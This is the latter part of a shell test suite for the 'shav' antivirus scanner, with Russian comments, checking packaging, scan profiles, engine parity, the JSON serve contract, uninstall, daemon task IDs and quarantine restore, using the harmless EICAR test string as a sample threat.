sh tools/mkrelease.sh "$T/p36-dist" >/dev/null 2>&1 || fail "пакеты: mkrelease"
ARC="$T/p36-dist/shav-$(sed -n 's/^VERSION="\([^"]*\)"/\1/p' shav | head -1).tar.gz"
[ -f "$ARC" ] || fail "пакеты: нет архива релиза"
tar -tzf "$ARC" | grep -q '^\./core-cpp/core.cpp$' || fail "пакеты: в архиве нет core-cpp/core.cpp"
tar -tzf "$ARC" | grep -q '^\./core-rs/src/main.rs$' || fail "пакеты: в архиве нет core-rs"
if tar -tzf "$ARC" | grep -q '^\./bin/'; then fail "пакеты: в архив попал собранный bin/"; fi
# .deb: имя, control и ключевые пути
sh tools/mkdeb.sh "$T/p36-deb" >/dev/null 2>&1 || fail "пакеты: mkdeb"
DEB=$(ls "$T/p36-deb"/*.deb 2>/dev/null | head -1)
[ -n "$DEB" ] || fail "пакеты: .deb не создан"
dpkg-deb -f "$DEB" Package | grep -qx 'shav' || fail "пакеты: Package в control"
dpkg-deb -c "$DEB" | grep -q './usr/bin/shav$' || fail "пакеты: нет /usr/bin/shav"
dpkg-deb -c "$DEB" | grep -q './usr/lib/shav/bin/shav-scan$' || fail "пакеты: нет ядра скана"
dpkg-deb -c "$DEB" | grep -q './usr/lib/shav/bin/pyengine.py$' || fail "пакеты: нет pyengine.py (#139)"
dpkg-deb -c "$DEB" | grep -q './usr/share/shav/db/signatures.db$' || fail "пакеты: нет базы"
# установленное дерево работает: версия и самотест из распакованного .deb
dpkg-deb -x "$DEB" "$T/p36-root" || fail "пакеты: dpkg-deb -x"
PATH="$T/p36-root/usr/bin:$PATH" SHAV_CONF="$T/p36-c.conf" SHAV_DB="$T/p36-db" \
  SHAV_STATE="$T/p36-st" shav selftest >/dev/null || fail "пакеты: selftest из .deb"
# #139: установленный пакет вне дерева поднимает PyEngine v2 при SHAV_PY_ENGINE=v2
printf 'hello\n' > "$T/p36-clean.txt"
( printf '{"cmd":"scan","path":"%s","db":"%s","opts":{"heur":"none"}}\n' \
    "$T/p36-clean.txt" "$T/p36-root/usr/share/shav/db/signatures.db"; sleep 0.4 ) \
  | SHAV_PY_ENGINE=v2 "$T/p36-root/usr/lib/shav/bin/shav-core-py" serve \
    > "$T/p36-serve.json" 2>"$T/p36-serve.err"
python3 - "$T/p36-serve.json" <<'PYEOF36' || fail "пакеты: SHAV_PY_ENGINE=v2 в .deb не поднял pyengine (#139)"
import json, sys
d = json.load(open(sys.argv[1]))
assert d.get("engine", {}).get("name") == "pyengine", d.get("engine")
print("   .deb: pyengine.py на месте, serve v2:", d["engine"]["name"])
PYEOF36
echo "   архив без git, .deb и запуск из пакета — ок"

echo "== 37. профили скана: fast без regex/эвристик, deep с ними (#125)"
P37="$T/p37"; mkdir -p "$P37"
printf 'prefix needle-xyz suffix\n' > "$P37/regex.txt"
printf 'R|needle-xyz|RegexOnly|high\n' > "$P37/db.txt"
mkdir -p "$P37/db" "$P37/state"
cp "$P37/db.txt" "$P37/db/signatures.db"
# ядро py: fast не должен найти regex-сигнатуру, deep — должен
SHAV_CONF=/dev/null python3 core-py/shav-core-py scan --db "$P37/db.txt" --profile fast "$P37/regex.txt" 2>/dev/null \
  | grep -q 'THREAT' && fail "профиль fast нашёл regex (py)"
SHAV_CONF=/dev/null python3 core-py/shav-core-py scan --db "$P37/db.txt" --profile deep "$P37/regex.txt" 2>/dev/null \
  | grep -q 'RegexOnly' || fail "профиль deep не нашёл regex (py)"
if [ -x bin/shav-scan ]; then
  bin/shav-scan scan --db "$P37/db.txt" --profile fast "$P37/regex.txt" 2>/dev/null \
    | grep -q 'THREAT' && fail "профиль fast нашёл regex (rs)"
  bin/shav-scan scan --db "$P37/db.txt" --profile deep "$P37/regex.txt" 2>/dev/null \
    | grep -q 'RegexOnly' || fail "профиль deep не нашёл regex (rs)"
  rc=0; bin/shav-scan scan --db "$P37/db.txt" --profile hybrid "$P37/regex.txt" >/dev/null 2>&1 || rc=$?
  [ "$rc" = 2 ] || fail "rs: неизвестный профиль должен давать код 2 (получено $rc)"
fi
# профиль виден в DONE, а связка его передаёт и не путает кэш
SHAV_CONF="$P37/c.conf" SHAV_DB="$P37/db" SHAV_STATE="$P37/state" \
  ./shav scan "$P37/regex.txt" --profile fast 2>/dev/null | grep -q 'profile=fast' \
  || fail "профиль не попал в DONE"
SHAV_CONF="$P37/c.conf" SHAV_DB="$P37/db" SHAV_STATE="$P37/state" \
  ./shav scan "$P37/regex.txt" --profile deep 2>/dev/null | grep -q 'RegexOnly' \
  || fail "deep после fast выдал кэш fast (ключ без профиля)"
SHAV_CONF="$P37/c.conf" SHAV_DB="$P37/db" SHAV_STATE="$P37/state" \
  ./shav scan "$P37/regex.txt" --profile hybrid >/dev/null 2>&1 && fail "связка приняла hybrid"
echo "   fast/deep в py и rs, профиль в DONE, кэш различает профили — ок"

echo "== 38. сравнение движков: rule-level отчёт без необъяснённых расхождений (#126)"
P38="$T/p38.json"
python3 tools/compare_engines.py --json "$P38" >/dev/null 2>&1 || fail "compare_engines: необъяснённые расхождения"
python3 - "$P38" <<'PYEOF38'
import json, sys
d = json.load(open(sys.argv[1]))
assert d["ok"] is True and d["unexplained"] == 0, d
assert d["db"]["sha256"], d
assert d["engines"], d
ids = {e["id"] for e in d["engines"]}
assert {"py-deep", "py-fast"} <= ids, ids
assert d["corpus"]["files"], d
assert isinstance(d["diffs"], list), d
print("   движки:", ", ".join(sorted(ids)), "· находок:",
      {e["id"]: e["threats"] for e in d["engines"]})
PYEOF38
echo "   сравнение движков: JSON с rule-level расхождениями — ок"

echo "== 39. установка: uninstall, диагностика копий и выбор GUI (#127–#129)"
P39="$T/p39"; mkdir -p "$P39/pref/bin" "$P39/pref/lib/shav/conf" "$P39/home"
cp shav "$P39/pref/bin/shav"
printf 'engine_default=py\n' > "$P39/pref/lib/shav/conf/shav.conf"
cp -R lib "$P39/pref/lib/shav/"
printf '%s\n' "$P39/pref/bin/shav" "$P39/pref/lib/shav" > "$P39/pref/lib/shav/.files"
_out=$(HOME="$P39/home" "$P39/pref/bin/shav" uninstall --dry-run)
printf '%s\n' "$_out" | grep -q "экземпляр: $P39/pref/bin/shav" || fail "uninstall: не показан экземпляр"
printf '%s\n' "$_out" | grep -q 'dry-run: ничего не изменено' || fail "uninstall --dry-run: нет пометки"
[ -x "$P39/pref/bin/shav" ] || fail "uninstall --dry-run удалил бинарник"
HOME="$P39/home" "$P39/pref/bin/shav" uninstall >/dev/null || fail "uninstall: код возврата"
[ -e "$P39/pref/bin/shav" ] && fail "uninstall оставил бинарник"
[ -e "$P39/pref/lib/shav" ] && fail "uninstall оставил каталог"
# без инвентаря — ничего не удаляем и код 1
mkdir -p "$P39/x/lib/shav/bin"; cp shav "$P39/x/lib/shav/shav"; cp -R lib "$P39/x/lib/shav/"
if "$P39/x/lib/shav/shav" uninstall >/dev/null 2>&1; then fail "uninstall без инвентаря вернул 0"; fi
[ -e "$P39/x/lib/shav/shav" ] || fail "uninstall без инвентаря удалил файл"
# version: запущенный путь и другие копии в PATH
mkdir -p "$P39/a/bin" "$P39/b/bin" "$P39/a/lib" "$P39/b/lib"
cp shav "$P39/a/shav"; cp shav "$P39/b/shav"
cp lib/quarantine.sh "$P39/a/lib/"; cp lib/quarantine.sh "$P39/b/lib/"
_out=$(PATH="$P39/a:$P39/b:$PATH" "$P39/b/shav" version 2>/dev/null)
printf '%s\n' "$_out" | grep -q "запущен: $P39/b/shav" || fail "version: не показан запущенный путь"
printf '%s\n' "$_out" | grep -q "$P39/a/shav" || fail "version: не показана другая копия"
# gui: явный выбор при отсутствии python/GTK — внятная ошибка, а не молчаливый переход
rc=0; PYTHON=/bin/false ./shav gui --gtk4 >/dev/null 2>"$P39/g.err" || rc=$?
[ "$rc" = 2 ] || fail "gui --gtk4 без GTK4: код $rc"
grep -q 'GTK4 недоступен' "$P39/g.err" || fail "gui --gtk4: нет причины отказа"
./shav help 2>/dev/null | grep -q 'shav uninstall' || fail "help без uninstall"
echo "   uninstall/dry-run, другие копии в PATH, явный GTK — ок"

echo "== 40. PyEngine: v2 совпадает с v1, serve отдаёт контракт (#121, #122)"
P40="$T/p40"; mkdir -p "$P40/c"
python3 - "$P40" <<'PYEOF40A'
import pathlib, sys
p = pathlib.Path(sys.argv[1])
(p / "c/eicar.com").write_bytes(
    b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*")
(p / "c/clean.txt").write_text("обычный текст без угроз\n")
(p / "c/hit.txt").write_text("prefix needle-xyz suffix\n")
(p / "c/photo.jpg.exe").write_text("MZ")
(p / "db.txt").write_text(
    "H|275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f|EICAR-Hash|high\n"
    "R|needle-xyz|RegexOnly|high\n")
PYEOF40A
_thr() {  # $1 — env-строка (может быть пустой), дальше пути
  local envs=$1; shift
  env $envs SHAV_CONF=/dev/null python3 core-py/shav-core-py scan \
      --db "$P40/db.txt" --heur none "$@" 2>/dev/null \
    | awk -F'\t' '$1=="THREAT"{print $2"|"$3"|"$5}' | sort
}
_old=$(_thr "" "$P40/c")
_new=$(_thr "SHAV_PY_ENGINE=v2" "$P40/c")
[ -n "$_old" ] || fail "40: v1 не нашёл находок на корпусе"
[ "$_old" = "$_new" ] || fail "40: v2 расходится с v1"
# чистый каталог: оба пути дают rc=0 и ни одной находки
mkdir -p "$P40/clean"; printf 'привет\n' > "$P40/clean/ok.txt"
SHAV_CONF=/dev/null python3 core-py/shav-core-py scan --db "$P40/db.txt" \
  --heur none "$P40/clean" >/dev/null 2>&1 || fail "40: v1 на чистом каталоге вернул не 0"
SHAV_CONF=/dev/null SHAV_PY_ENGINE=v2 python3 core-py/shav-core-py scan \
  --db "$P40/db.txt" --heur none "$P40/clean" >/dev/null 2>&1 \
  || fail "40: v2 на чистом каталоге вернул не 0"
# serve: структурированный ответ вместо разбора текста
( printf '{"cmd":"scan","path":"%s","db":"%s","opts":{"py_engine":"v2","heur":"none"}}\n' \
    "$P40/c" "$P40/db.txt"; sleep 0.4 ) \
  | python3 core-py/shav-core-py serve > "$P40/serve.json" 2>"$P40/serve.err"
python3 - "$P40/serve.json" <<'PYEOF40' || fail "40: контракт serve не выполнен"
import json, re, sys
d = json.load(open(sys.argv[1]))
assert d.get("contract") == "shav-result/1", d.get("contract")
assert d.get("engine", {}).get("name") == "pyengine", d.get("engine")
assert d.get("status") == "findings" and d.get("rc") == 1, (d.get("status"), d.get("rc"))
st = d.get("stats") or {}
assert st.get("scanned", 0) >= 3, st
f = d.get("findings") or []
assert f, "нет находок"
ids = [x.get("rule_id", "") for x in f]
assert all(re.fullmatch(r"[A-Z]-[0-9a-f]{10}", i) for i in ids), ids
assert len(set(ids)) >= 2, ids
cov = d.get("coverage") or {}
assert "H" in cov.get("groups_applied", []), cov
assert cov.get("rules_total") == 2, cov
db = d.get("db") or {}
assert re.fullmatch(r"[0-9a-f]{64}", db.get("revision", "")), db
print("   контракт:", d["status"], "· rule_id:", ids[:3],
      "· ревизия базы:", db["revision"][:12])
PYEOF40
echo "   v1=v2 на корпусе, serve отдаёт contract/rule_id/coverage — ок"
echo "== 41. снимок базы: ревизия на скан, неприменённые группы (#123)"
P41="$T/p41"; mkdir -p "$P41/c" "$P41/db" "$P41/state"
printf 'prefix needle-xyz suffix\n' > "$P41/c/f.txt"
printf 'R|needle-xyz|RegexOnly|high\n' > "$P41/db/signatures.db"
SHAV_CONF=/dev/null python3 core-py/shav-core-py scan --db "$P41/db/signatures.db" \
  --cache "$P41/state/v.cache" --heur none "$P41/c" 2>/dev/null | grep -q RegexOnly \
  || fail "41: правило не сработало на первой ревизии"
# новая ревизия базы: кэш старой не должен выдавать прежний вердикт
printf 'R|needle-xyz|RegexOnly|high\nR|prefix|PrefixRule|medium\n' > "$P41/db/signatures.db"
SHAV_CONF=/dev/null python3 core-py/shav-core-py scan --db "$P41/db/signatures.db" \
  --cache "$P41/state/v.cache" --heur none "$P41/c" 2>/dev/null | grep -q PrefixRule \
  || fail "41: скан взял кэш старой ревизии базы"
# неподдерживаемый тип в базе виден в покрытии, а не молча теряется
printf 'R|needle-xyz|RegexOnly|high\nZ|weird|Unknown|high\n' > "$P41/db/signatures.db"
( printf '{"cmd":"scan","path":"%s","db":"%s","opts":{"heur":"none"}}\n' \
    "$P41/c" "$P41/db/signatures.db"; sleep 0.4 ) \
  | python3 core-py/shav-core-py serve > "$P41/serve.json" 2>/dev/null
python3 - "$P41/serve.json" <<'PYEOF41' || fail "41: покрытие не показывает неприменённые группы"
import json, sys
d = json.load(open(sys.argv[1]))
cov = d.get("coverage") or {}
assert cov.get("unsupported_kinds") == ["Z"], cov
sk = cov.get("groups_skipped", [])
assert any(s.get("group") == "Z" and s.get("reason") == "тип не поддерживается"
           for s in sk), sk
print("   группа Z не применена и это видно; ревизия:",
      (d.get("db") or {}).get("revision", "")[:12])
PYEOF41
( printf '{"cmd":"scan","path":"%s","db":"%s","opts":{"profile":"fast"}}\n' \
    "$P41/c" "$P41/db/signatures.db"; sleep 0.3 ) \
  | python3 core-py/shav-core-py serve > "$P41/fast.json" 2>/dev/null
python3 - "$P41/fast.json" <<'PYEOF41F' || fail "41: fast не отметил причину пропуска regex"
import json, sys
d = json.load(open(sys.argv[1]))
names = [f.get("name") for f in d.get("findings", [])]
assert "RegexOnly" not in names, names
sk = {s.get("group"): s.get("reason")
      for s in d.get("coverage", {}).get("groups_skipped", [])}
assert sk.get("R") == "profile=fast", sk
print("   fast: regex не применён, причина в покрытии — ок")
PYEOF41F
echo "   ревизия базы и неприменённые группы видны в отчёте — ок"

echo "== 42. Rust serve: два запроса одним процессом, rule_id как у py (#124)"
if [ -x bin/shav-scan ]; then
  P42="$T/p42"; mkdir -p "$P42/c"
  python3 - "$P42" <<'PYEOF42A'
import pathlib, sys
p = pathlib.Path(sys.argv[1])
(p / "c/eicar.com").write_bytes(
    b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*")
PYEOF42A
  ( printf '{"cmd":"scan","path":"%s","db":"db/signatures.db"}\n' "$P42/c"
    printf '{"cmd":"check","path":"%s","db":"db/signatures.db"}\n' "$P42/c/eicar.com"
    sleep 0.5 ) | bin/shav-scan serve > "$P42/out.json" 2>"$P42/err"
  [ "$(wc -l < "$P42/out.json")" = 2 ] \
    || fail "42: serve писал в stdout лишнее или потерял ответ ($(cat "$P42/out.json" | head -3))"
  ( printf '{"cmd":"scan","path":"%s","db":"db/signatures.db"}\n' "$P42/c"; sleep 0.4 ) \
    | python3 core-py/shav-core-py serve > "$P42/py.json" 2>/dev/null
  python3 - "$P42/out.json" "$P42/py.json" <<'PYEOF42' || fail "42: Rust serve не совпал с py"
import json, sys
rs = [json.loads(l) for l in open(sys.argv[1]) if l.startswith("{")]
py = json.load(open(sys.argv[2]))
assert len(rs) == 2, len(rs)
assert all(d.get("contract") == "shav-result/1" for d in rs), rs
assert rs[0]["engine"]["name"] == "rs-core", rs[0]["engine"]
assert rs[0]["status"] == "findings" and rs[0]["rc"] == 1, rs[0]["status"]
assert rs[0]["stats"]["scanned"] >= 1, rs[0]["stats"]
by_name = lambda d: {f["name"]: f["rule_id"] for f in d.get("findings", [])}
a, b = by_name(rs[0]), by_name(py)
common = set(a) & set(b)
assert common, (a, b)
for n in common:
    assert a[n] == b[n], (n, a[n], b[n])
assert (rs[0].get("db") or {}).get("revision") == (py.get("db") or {}).get("revision"), \
    (rs[0].get("db"), py.get("db"))
print("   два ответа одного процесса, rule_id и ревизия базы совпадают с py — ок")
PYEOF42
else
  echo "   bin/shav-scan нет — секция пропущена"
fi

echo "== 43. аудит 6.4.1: ID задач shavd и dry-run карантина (#141, #143)"
P43="$T/p43"; mkdir -p "$P43/db" "$P43/state" "$P43/run"
cp db/signatures.db "$P43/db/signatures.db"
printf 'hello\n' > "$P43/f.txt"
python3 - "$P43" "$PWD" <<'PYEOF43'
import json, os, socket, sqlite3, subprocess, sys, time
p, root = sys.argv[1], sys.argv[2]
env = dict(os.environ)
env.update({"SHAV_DB": p + "/db", "SHAV_STATE": p + "/state",
            "XDG_RUNTIME_DIR": p + "/run",
            "PATH": root + "/bin:" + env.get("PATH", "")})
shav = os.path.join(root, "shav")
sk = os.path.join(p, "run", "shav.sock")

def run(*args):
    return subprocess.run([shav] + list(args), env=env,
                          capture_output=True, text=True)

def rpc(req, timeout=10):
    c = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
    c.settimeout(timeout)
    c.connect(sk)
    c.sendall((json.dumps(req) + "\n").encode())
    buf = b""
    while b"\n" not in buf:
        ch = c.recv(65536)
        if not ch:
            break
        buf += ch
    c.close()
    return json.loads(buf.decode("utf-8", "replace").splitlines()[0])

def start():
    r = run("daemon", "start")
    assert r.returncode == 0, (r.stdout, r.stderr)
    for _ in range(80):
        try:
            if rpc({"cmd": "ping"}, 2).get("ok"):
                return
        except Exception:
            time.sleep(0.1)
    raise AssertionError("демон не поднялся")

def stop():
    r = run("daemon", "stop")
    assert r.returncode == 0, (r.stdout, r.stderr)

def submit():
    r = rpc({"cmd": "task_submit", "path": os.path.join(p, "f.txt"),
             "engine": "py"})
    assert r.get("ok") and r.get("task_id"), r
    tid = r["task_id"]
    for _ in range(120):
        t = rpc({"cmd": "task_get", "id": tid}).get("task") or {}
        if t.get("status") in ("done", "error", "interrupted"):
            return tid
        time.sleep(0.1)
    raise AssertionError("задача не завершилась")

start()
t1 = submit()
stop(); start()
t2 = submit()
assert t2 != t1, (t1, t2)
# обрыв: незавершённая задача старого журнала и потеря meta не дают повторить ID
stop()
hdb = os.path.join(p, "state", "history.db")
db = sqlite3.connect(hdb)
db.execute("INSERT INTO events(ts, kind, payload) VALUES(?,?,?)",
           (time.time(), "task_submit",
            json.dumps({"task_id": "t97", "path": p + "/f.txt",
                        "engine": "py"})))
db.execute("DELETE FROM meta WHERE key='task_seq'")
db.commit(); db.close()
start()
tasks = {t["id"]: t["status"] for t in rpc({"cmd": "task_list"}).get("tasks", [])}
assert tasks.get("t97") == "interrupted", tasks
t3 = submit()
assert t3 not in (t1, t2, "t97"), (t1, t2, t3)
# очистка журнала не должна освобождать старые ID
stop()
db = sqlite3.connect(hdb)
db.execute("DELETE FROM events")
db.commit(); db.close()
start()
t4 = submit()
assert t4 not in (t1, t2, t3, "t97"), (t1, t2, t3, t4)
stop()
print("   #141: ID задач не повторяются:", t1, t2, t3, t4)
PYEOF43

# #143: dry-run restore не создаёт каталог и не трогает карантин
P43Q="$T/p43-q"; QS="$P43Q/state"; QF="$P43Q/src/x.bin"
mkdir -p "$P43Q/src"
printf 'X5O!P%%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*' > "$QF"
qid=$(SHAV_STATE="$QS" sh -c '
  . "$0/lib/quarantine.sh"
  quarantine_add "$1" TestSig
' "$PWD" "$QF" | awk -F'\t' '$1=="QMOV"{print $3}')
[ -n "$qid" ] || fail "43: quarantine_add не выдал id"
[ ! -e "$QF" ] || fail "43: файл не перемещён в карантин"
rmdir "$P43Q/src" || fail "43: не удалось убрать каталог-источник"
MSUM=$(sha256sum "$QS/quarantine/manifest.db" | awk '{print $1}')
SHAV_CONF="$P43Q/c.conf" SHAV_DB="$P43Q/db" SHAV_STATE="$QS" \
  ./shav quarantine restore "$qid" --dry-run > "$P43Q/dry.out" 2>&1 \
  || fail "43: restore --dry-run завершился ошибкой"
grep -q 'предпросмотр' "$P43Q/dry.out" || fail "43: dry-run не показал предпросмотр"
[ ! -d "$P43Q/src" ] || fail "43: dry-run создал каталог назначения (#143)"
[ -f "$QS/quarantine/$qid" ] || fail "43: dry-run тронул файл карантина"
[ "$(sha256sum "$QS/quarantine/manifest.db" | awk '{print $1}')" = "$MSUM" ] \
  || fail "43: dry-run изменил манифест карантина"
SHAV_CONF="$P43Q/c.conf" SHAV_DB="$P43Q/db" SHAV_STATE="$QS" \
  ./shav quarantine restore "$qid" > "$P43Q/real.out" 2>&1 \
  || fail "43: обычное восстановление не сработало"
[ -f "$QF" ] || fail "43: файл не возвращён на место"
echo "   #143: dry-run ничего не создаёт, обычное восстановление работает — ок"

echo "ВСЕ ТЕСТЫ ПРОЙДЕНЫ"
